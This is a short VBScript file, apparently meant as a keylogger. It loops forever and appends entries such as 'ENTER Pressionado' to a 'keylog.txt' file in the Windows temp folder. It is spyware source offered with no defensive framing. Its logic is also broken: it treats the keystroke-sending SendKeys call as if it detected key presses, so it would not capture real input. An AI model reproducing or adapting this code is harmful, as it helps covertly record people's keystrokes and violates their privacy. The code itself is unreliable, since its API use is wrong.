Dim objFSO, objFile, strLogFile, objShell, keyPressed


strLogFile = CreateObject("Scripting.FileSystemObject").GetSpecialFolder(2) & "\keylog.txt"


Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objFile = objFSO.OpenTextFile(strLogFile, 8, True)


Set objShell = CreateObject("WScript.Shell")

Do
    For i = 1 To 255
        If objShell.AppActivate(" ") Then
            If objShell.SendKeys("{NUMLOCK}") Then
                If objShell.SendKeys("{CAPSLOCK}") Then 
                  WScript.Sleep 100
                Else
                  keyPressed = ""
                End If
            Else
            End If
            
            If objShell.SendKeys("{ENTER}") Then
                objFile.WriteLine "ENTER Pressionado"
            End If
        ElseIf objShell.SendKeys (" ")Then
          
        End If
    Next
    WScript.Sleep 100 
Loop
